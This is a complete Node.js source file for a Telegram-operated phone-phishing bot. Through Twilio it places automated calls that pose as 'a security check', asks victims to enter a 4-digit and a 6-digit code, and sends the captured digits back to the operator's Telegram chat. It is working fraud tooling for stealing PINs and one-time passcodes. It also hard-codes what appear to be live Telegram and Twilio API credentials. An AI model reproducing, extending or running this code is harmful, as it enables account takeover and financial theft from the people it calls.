const TelegramBot = require('node-telegram-bot-api');
const twilio = require('twilio');
const express = require('express');

const MY_NUMBER = '+18882694120';
const bot = new TelegramBot('9001842380:AAFyDRGCHQoWYKLXP0qKr8ff9mTfTNFue7c', {
  polling: true,
  request: { agentOptions: { family: 4 } }
});
const client = twilio('AC4026bcb64713e8b0ce82e0f1ed799ebe', '11b7e074fb9ea1a556cda82a783c496e');
const app = express();
app.use(express.urlencoded({ extended: false }));

let callRequests = {};

function decodeKeypad(input) {
  const map = {
    '2':'abc','3':'def','4':'ghi','5':'jkl',
    '6':'mno','7':'pqrs','8':'tuv','9':'wxyz','0':' '
  };
  return input.split(' ').map(code => {
    if (!code) return '';
    const key = code[0];
    const idx = code.length - 1;
    return map[key] ? map[key][idx] : '';
  }).join('');
}

bot.on('message', (msg) => {
  callRequests[msg.chat.id] = msg.chat.id;
});

bot.onText(/\/start/, (msg) => {
  bot.sendMessage(msg.chat.id, 'Use /call +15551234567');
});

bot.onText(/\/call (\+[\d]+)/, (msg, match) => {
  const number = match[1];
  callRequests[number] = msg.chat.id;

  client.calls.create({
    from: MY_NUMBER,
    to: number,
    twiml: `<Response>
      <Say>Hi, this is a security check.</Say>
      <Say>Please enter your 4 digit code.</Say>
      <Gather numDigits="4" finishOnKey="#"
        action="https://93c8ac71-1c4c-4d9a-9931-6f42177b225e-00-11r6kev944trm.worf.replit.dev/webhook?step=1" method="POST">
        <Music>https://93c8ac71-1c4c-4d9a-9931-6f42177b225e-00-11r6kev944trm.worf.replit.dev/music.mp3</Music>
      </Gather>
      <Say>Now enter your 6 digit code.</Say>
      <Gather numDigits="6" finishOnKey="#"
        action="https://93c8ac71-1c4c-4d9a-9931-6f42177b225e-00-11r6kev944trm.worf.replit.dev/webhook?step=2" method="POST">
        <Music>https://93c8ac71-1c4c-4d9a-9931-6f42177b225e-00-11r6kev944trm.worf.replit.dev/music.mp3</Music>
      </Gather>
      <Say>Thank you, goodbye.</Say>
    </Response>`
  });

  bot.sendMessage(msg.chat.id, 'Calling ' + number + '...');
});

app.get('/music.mp3', (req, res) => {
  res.sendFile('/home/runner/music.mp3');
});

app.post('/webhook', (req, res) => {
  const digits = req.body.Digits || 'No input';
  const to = req.body.To;
  const step = req.query.step;
  const chatId = callRequests[to];

  if (chatId) {
    const decoded = decodeKeypad(digits);
    if (step === '1') {
      bot.sendMessage(chatId, 'Code 1: ' + digits + ' ("' + decoded + '")');
    } else if (step === '2') {
      bot.sendMessage(chatId, 'Code 2: ' + digits + ' ("' + decoded + '")');
    }
  }

  res.type('text/xml');
  res.send('<Response><Say>Thank you.</Say></Response>');
});

app.listen(process.env.PORT || 3000);
console.log('Bot is running...');
